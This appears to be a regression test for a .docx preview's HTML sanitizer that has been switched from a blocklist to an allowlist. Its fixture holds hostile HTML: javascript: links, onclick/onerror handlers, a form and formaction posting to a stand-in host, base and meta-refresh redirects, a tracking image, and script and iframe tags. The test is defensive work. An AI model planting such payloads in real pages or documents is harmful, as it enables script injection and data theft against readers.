# 12 Dec 2026: review 1.9. The .docx preview cleaned mammoth's HTML with a blocklist (script, style, iframe, object, embed, on*, non-http href)
# before innerHTML. A blocklist misses form/formaction, svg, math, base, meta, style="" and remote img/src. Now an allowlist: a short
# list of text elements, a[href=http(s)], img[src=data:image/…], colspan/rowspan; unknown wrappers are replaced by their content.
# The converter is stubbed (window.mammoth) so the test decides exactly what HTML comes out of it. No network.
# Checks 1-3 FAILED on the build before the fix (v3parts/f_journal.py); 4-5 make sure a normal document still shows.
from harness import *
BAD = """<p onclick="window.__xss=1" style="position:fixed" class="c" id="i">فقرة <strong>تقيلة</strong> و <em>مايلة</em></p>
<form action="https://collect.example/"><input name="p" value="v"><button formaction="https://collect.example/x">ابعت</button></form>
<svg><a xlink:href="javascript:window.__xss=1"><text>svg-text</text></a></svg><math><mi xlink:href="javascript:window.__xss=1">math-text</mi></math>
<base href="https://collect.example/"><meta http-equiv="refresh" content="0;url=https://collect.example/"><link rel="stylesheet" href="https://collect.example/x.css">
<img src="https://collect.example/track.png" alt="برّه"><img src="data:image/png;base64,iVBORw0KGgo=" alt="جوّه" onerror="window.__xss=1" width="9999">
<a href="javascript:window.__xss=1">js</a> <a href="https://example.com/ok" style="position:fixed" onclick="window.__xss=1">لينك</a>
<table border="9"><tr><td colspan="2" style="x" bgcolor="red">خانة</td><th rowspan="javascript:1">راس</th></tr></table>
<h2 class="c">عنوان</h2><ul><li>بند</li></ul><div><span>جوه div و span</span></div>
<iframe src="https://collect.example/"></iframe><script>window.__xss=1</script><style>*{display:none}</style><video src="https://collect.example/v.mp4" controls></video>"""
JS = """async html=>{window.mammoth={convertToHtml:async()=>({value:html})};mammothP=null;
  const out=await docxHtml(new Blob(["x"]));const d=new DOMParser().parseFromString('<div id="r">'+out+'</div>','text/html').getElementById('r');
  return {tags:[...new Set([...d.querySelectorAll('*')].map(e=>e.localName))].sort(),
    attrs:[...d.querySelectorAll('*')].flatMap(e=>[...e.attributes].map(a=>e.localName+'.'+a.name+'='+a.value)),text:d.textContent,html:out}}"""
ALLOWED = {"p", "h1", "h2", "h3", "h4", "h5", "h6", "ul", "ol", "li", "table", "thead", "tbody", "tfoot", "tr", "td", "th", "b", "strong", "i", "em", "u", "s", "sup", "sub", "br", "a", "img"}
with page(1280, 800) as pg:
    pg.csp_expected = True   # hostile HTML on purpose: the browser reports the handlers it finds in it, also in a parsed copy that never runs
    r = pg.evaluate(JS, BAD)
    extra = sorted(set(r["tags"]) - ALLOWED)
    ok(not extra, f"1. only text elements come out of the preview; not allowed: {extra}")
    bad_attr = [a for a in r["attrs"] if not (a.startswith("a.href=https://") or a.startswith("img.src=data:image/") or a.startswith("img.alt=") or a in ("a.target=_blank", "a.rel=noopener", "td.colspan=2")
                                               or a.split("=")[0].endswith(".dir"))]
    ok(not bad_attr, f"2. only href (http), src (data:image), alt, colspan/rowspan, dir, target, rel are kept; others: {bad_attr}")
    ok("collect.example" not in r["html"] and "javascript:" not in r["html"] and "__xss" not in r["html"], "3. no outside address, javascript: or handler text is left in the HTML " + r["html"][:0])
    ok(all(w in r["text"] for w in ["فقرة", "تقيلة", "مايلة", "لينك", "خانة", "راس", "عنوان", "بند", "جوه div و span", "ابعت"]), "4. the document's own words are all still there " + repr(r["text"][:120]))
    ok("img.src=data:image/png;base64,iVBORw0KGgo=" in r["attrs"] and "a.href=https://example.com/ok" in r["attrs"] and "td.colspan=2" in r["attrs"] and {"strong", "em", "table", "h2", "li"} <= set(r["tags"]), "5. normal parts are kept: embedded picture, http link, colspan, bold, table, heading, list")
    ok(pg.evaluate("window.__xss||0") == 0, "nothing ran")
done()
